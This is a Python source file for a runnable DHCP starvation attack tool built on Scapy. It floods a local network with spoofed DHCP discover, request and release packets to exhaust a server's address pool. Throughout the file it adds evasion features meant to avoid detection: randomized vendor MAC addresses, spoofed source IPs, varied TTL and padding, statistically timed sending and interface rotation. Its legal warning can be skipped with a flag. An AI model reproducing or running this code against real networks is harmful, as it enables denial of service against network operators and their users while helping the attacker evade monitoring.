#!/usr/bin/env python3
"""
Enhanced DHCP Starvation Tool with Advanced Stealth Features

Author: Your Name
Version: 1.0.0
License: MIT

Description:
    A sophisticated DHCP starvation tool designed for educational and authorized
    penetration testing purposes. Implements multiple stealth techniques to
    evade detection while exhausting DHCP server IP pools.

Features:
    - Time-based stealth with human-like timing patterns
    - MAC address diversity using realistic vendor OUIs
    - Traffic pattern masking to mimic legitimate DHCP flows
    - Adaptive rate control based on network conditions
    - Source IP masking with private IP ranges
    - Network interface rotation for evasion
    - Timing obfuscation using statistical distributions

⚠️  WARNING: This tool is for educational purposes only.
    Only use on networks you own or have explicit permission to test.
"""

import os
import random
import time
import threading
import argparse
import socket
import subprocess
import sys
from datetime import datetime

try:
    from scapy.all import (
        Ether, IP, UDP, BOOTP, DHCP, sendp, conf, RandMAC
    )
    import numpy as np
except ImportError as e:
    print(f"❌ Error: Required dependencies not installed: {e}")
    print("💡 Solution: Run 'pip install -r requirements.txt'")
    sys.exit(1)

# DHCP Starvation with Enhanced Stealth
class EnhancedDHCPStarvation:
    def __init__(self, interface='eth0', rate=10, duration=60):
        self.interface = interface
        self.base_rate = rate
        self.current_rate = rate
        self.duration = duration
        self.packet_count = 0
        self.start_time = time.time()
        self.running = True
        
        # Configure Scapy
        conf.checkIPaddr = False
        conf.iface = interface
        
        # OUI (Organizationally Unique Identifier) listesi - gerçek vendor MAC'leri
        self.vendor_ouis = [
            '00:50:56',  # VMware
            '08:00:27',  # VirtualBox
            '52:54:00',  # QEMU
            '00:0C:29',  # VMware
            '00:1C:42',  # Parallels
            '00:15:5D',  # Microsoft Hyper-V
            '00:16:3E',  # Xen
            '02:42:AC',  # Docker
            'AA:BB:CC',  # Generic
            '12:34:56'   # Generic
        ]
        
        # Private IP ranges for source IP masking
        self.private_ranges = [
            '10.0.0.0/8',
            '172.16.0.0/12', 
            '192.168.0.0/16'
        ]
        
        # Available interfaces
        self.available_interfaces = self.get_available_interfaces()
        
        print(f"[+] Enhanced DHCP Starvation initialized")
        print(f"[+] Interface: {self.interface}")
        print(f"[+] Base rate: {self.base_rate} packets/sec")
        print(f"[+] Duration: {self.duration} seconds")
        print(f"[+] Available interfaces: {self.available_interfaces}")

    def get_available_interfaces(self):
        """Get available network interfaces"""
        interfaces = []
        try:
            # Linux/Unix systems
            result = subprocess.run(['ip', 'link', 'show'], capture_output=True, text=True)
            for line in result.stdout.split('\n'):
                if ': ' in line and 'state UP' in line:
                    iface = line.split(':')[1].strip()
                    if iface != 'lo':  # Skip loopback
                        interfaces.append(iface)
        except:
            # Fallback to common interfaces
            interfaces = ['eth0', 'wlan0', 'en0', 'en1']
        
        return interfaces if interfaces else ['eth0']

    def generate_realistic_mac(self):
        """Generate realistic MAC address with vendor OUI"""
        vendor = random.choice(self.vendor_ouis)
        # Son 3 byte rastgele
        suffix = ':'.join([f'{random.randint(0,255):02x}' for _ in range(3)])
        return f"{vendor}:{suffix}"

    def get_random_private_ip(self):
        """Get random IP from private ranges"""
        range_choice = random.choice(self.private_ranges)
        if range_choice == '10.0.0.0/8':
            return f"10.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
        elif range_choice == '172.16.0.0/12':
            return f"172.{random.randint(16,31)}.{random.randint(0,255)}.{random.randint(1,254)}"
        else:  # 192.168.0.0/16
            return f"192.168.{random.randint(0,255)}.{random.randint(1,254)}"

    def mimic_legitimate_traffic(self):
        """Mimic legitimate DHCP traffic patterns"""
        # %70 Discover, %20 Request, %10 Release
        traffic_type = random.choices(
            ['discover', 'request', 'release'], 
            weights=[70, 20, 10]
        )[0]
        
        return traffic_type

    def create_dhcp_packet(self, packet_type='discover'):
        """Create DHCP packet with stealth features"""
        src_mac = self.generate_realistic_mac()
        src_ip = self.get_random_private_ip() if random.random() < 0.3 else '0.0.0.0'
        
        if packet_type == 'discover':
            options = [('message-type', 'discover'), ('end')]
        elif packet_type == 'request':
            options = [('message-type', 'request'), ('requested_addr', self.get_random_private_ip()), ('end')]
        elif packet_type == 'release':
            options = [('message-type', 'release'), ('end')]
        
        # Add random padding to vary packet size
        if random.random() < 0.2:
            padding = ''.join(random.choices('0123456789abcdef', k=random.randint(10, 50)))
            options.append(('pad', padding))
        
        packet = Ether(dst='ff:ff:ff:ff:ff:ff', src=src_mac) \
                / IP(src=src_ip, dst='255.255.255.255', ttl=random.randint(64, 255)) \
                / UDP(sport=68, dport=67) \
                / BOOTP(op=1, chaddr=src_mac) \
                / DHCP(options=options)
        
        return packet

    def adaptive_rate_control(self):
        """Adaptive rate limiting based on network conditions"""
        # Simulate network response detection
        current_time = time.time()
        elapsed = current_time - self.start_time
        
        # Adjust rate based on elapsed time (simulate network response)
        if elapsed < 10:
            # Slow start
            self.current_rate = min(self.base_rate * 0.5, 5)
        elif elapsed < 30:
            # Ramp up
            self.current_rate = min(self.base_rate * 1.5, 20)
        else:
            # Maintain or reduce
            self.current_rate = max(self.base_rate * 0.8, 5)

    def human_like_timing(self):
        """Generate human-like timing using Poisson distribution"""
        # Poisson distribution for realistic intervals
        rate = 1.0 / self.current_rate  # Convert to packets per second
        interval = np.random.exponential(rate)
        return max(0.01, min(interval, 5.0))  # Clamp between 10ms and 5s

    def rotate_interface(self):
        """Rotate network interface periodically"""
        if self.packet_count % 100 == 0 and len(self.available_interfaces) > 1:
            old_interface = self.interface
            self.interface = random.choice(self.available_interfaces)
            conf.iface = self.interface
            print(f"[*] Interface rotated: {old_interface} -> {self.interface}")

    def send_stealth_packet(self):
        """Send a single stealth DHCP packet"""
        try:
            # Rotate interface periodically
            self.rotate_interface()
            
            # Choose traffic type
            traffic_type = self.mimic_legitimate_traffic()
            
            # Create packet
            packet = self.create_dhcp_packet(traffic_type)
            
            # Send packet
            sendp(packet, iface=self.interface, verbose=0)
            
            self.packet_count += 1
            
            # Adaptive rate control
            self.adaptive_rate_control()
            
            # Human-like timing
            delay = self.human_like_timing()
            time.sleep(delay)
            
            return True
            
        except Exception as e:
            print(f"[-] Error sending packet: {e}")
            return False

    def monitor_progress(self):
        """Monitor and display progress"""
        while self.running:
            elapsed = time.time() - self.start_time
            if elapsed >= self.duration:
                break
                
            remaining = self.duration - elapsed
            print(f"[*] Progress: {elapsed:.1f}s/{self.duration}s | "
                  f"Packets: {self.packet_count} | "
                  f"Rate: {self.current_rate:.1f} pps | "
                  f"Remaining: {remaining:.1f}s")
            
            time.sleep(10)  # Update every 10 seconds

    def start_attack(self):
        """Start the enhanced DHCP starvation attack"""
        print(f"[+] Starting enhanced DHCP starvation attack...")
        print(f"[+] Target interface: {self.interface}")
        print(f"[+] Attack duration: {self.duration} seconds")
        print(f"[+] Features enabled: Stealth timing, MAC diversity, traffic masking, rate control")
        
        # Start monitoring thread
        monitor_thread = threading.Thread(target=self.monitor_progress)
        monitor_thread.daemon = True
        monitor_thread.start()
        
        try:
            start_time = time.time()
            
            while time.time() - start_time < self.duration and self.running:
                if not self.send_stealth_packet():
                    time.sleep(0.1)  # Brief pause on error
                    
        except KeyboardInterrupt:
            print(f"\n[!] Attack interrupted by user")
        finally:
            self.running = False
            elapsed = time.time() - start_time
            print(f"\n[+] Attack completed!")
            print(f"[+] Total packets sent: {self.packet_count}")
            print(f"[+] Duration: {elapsed:.1f} seconds")
            print(f"[+] Average rate: {self.packet_count/elapsed:.1f} packets/second")

def print_banner():
    """Print application banner"""
    banner = """
    ╔══════════════════════════════════════════════════════════════╗
    ║              Enhanced DHCP Starvation Tool v1.0.0            ║
    ║                                                              ║
    ║  Advanced Stealth Features for Educational Use Only          ║
    ║                                                              ║
    ║  ⚠️  WARNING: Only use on authorized networks!               ║
    ╚══════════════════════════════════════════════════════════════╝
    """
    print(banner)

def print_legal_warning():
    """Print legal warning"""
    warning = """
    ⚠️  LEGAL WARNING:
    This tool is for educational and authorized penetration testing only.
    Using this tool against networks without permission is ILLEGAL.
    
    By continuing, you agree that:
    - You have proper authorization to test the target network
    - You understand the legal implications of unauthorized testing
    - You will not use this tool for malicious purposes
    """
    print(warning)
    
    response = input("Do you agree to these terms? (yes/no): ").lower().strip()
    if response != 'yes':
        print("Exiting. Only use this tool with proper authorization.")
        sys.exit(1)

def main():
    """Main application entry point"""
    parser = argparse.ArgumentParser(
        description='Enhanced DHCP Starvation with Advanced Stealth Features',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  %(prog)s                           # Default settings
  %(prog)s -i wlan0 -r 15 -d 120     # Custom interface and parameters
  %(prog)s --list-interfaces          # List available interfaces

Legal Notice:
  This tool is for educational and authorized testing only.
  Ensure you have proper permission before testing any network.
        """
    )
    
    parser.add_argument('-i', '--interface', default='eth0', 
                       help='Network interface to use (default: eth0)')
    parser.add_argument('-r', '--rate', type=int, default=10,
                       help='Base packet rate per second (default: 10)')
    parser.add_argument('-d', '--duration', type=int, default=60,
                       help='Attack duration in seconds (default: 60)')
    parser.add_argument('--list-interfaces', action='store_true',
                       help='List available interfaces and exit')
    parser.add_argument('--skip-warning', action='store_true',
                       help='Skip legal warning (not recommended)')
    
    args = parser.parse_args()
    
    # Print banner
    print_banner()
    
    # Show legal warning unless skipped
    if not args.skip_warning:
        print_legal_warning()
    
    if args.list_interfaces:
        try:
            result = subprocess.run(['ip', 'link', 'show'], capture_output=True, text=True)
            print("Available network interfaces:")
            print("-" * 40)
            for line in result.stdout.split('\n'):
                if ': ' in line and 'state UP' in line:
                    iface = line.split(':')[1].strip()
                    if iface != 'lo':
                        print(f"  ✓ {iface}")
            print("\nUse -i/--interface to specify which interface to use.")
        except Exception as e:
            print(f"Could not detect interfaces: {e}")
            print("Using default interface: eth0")
        return
    
    # Check if running as root (Unix-like systems)
    if hasattr(os, 'geteuid') and os.geteuid() != 0:
        print("❌ Error: This script requires root privileges to send raw packets")
        print("💡 Solution: Run with 'sudo python3 enhanced_dhcp_starvation.py'")
        return
    
    # Validate parameters
    if args.rate <= 0 or args.rate > 1000:
        print("❌ Error: Rate must be between 1 and 1000 packets per second")
        return
    
    if args.duration <= 0 or args.duration > 3600:
        print("❌ Error: Duration must be between 1 and 3600 seconds")
        return
    
    try:
        # Initialize and start attack
        attacker = EnhancedDHCPStarvation(
            interface=args.interface,
            rate=args.rate,
            duration=args.duration
        )
        
        attacker.start_attack()
        
    except KeyboardInterrupt:
        print("\n🛑 Attack interrupted by user")
    except Exception as e:
        print(f"❌ Unexpected error: {e}")
        return

if __name__ == "__main__":
    main()
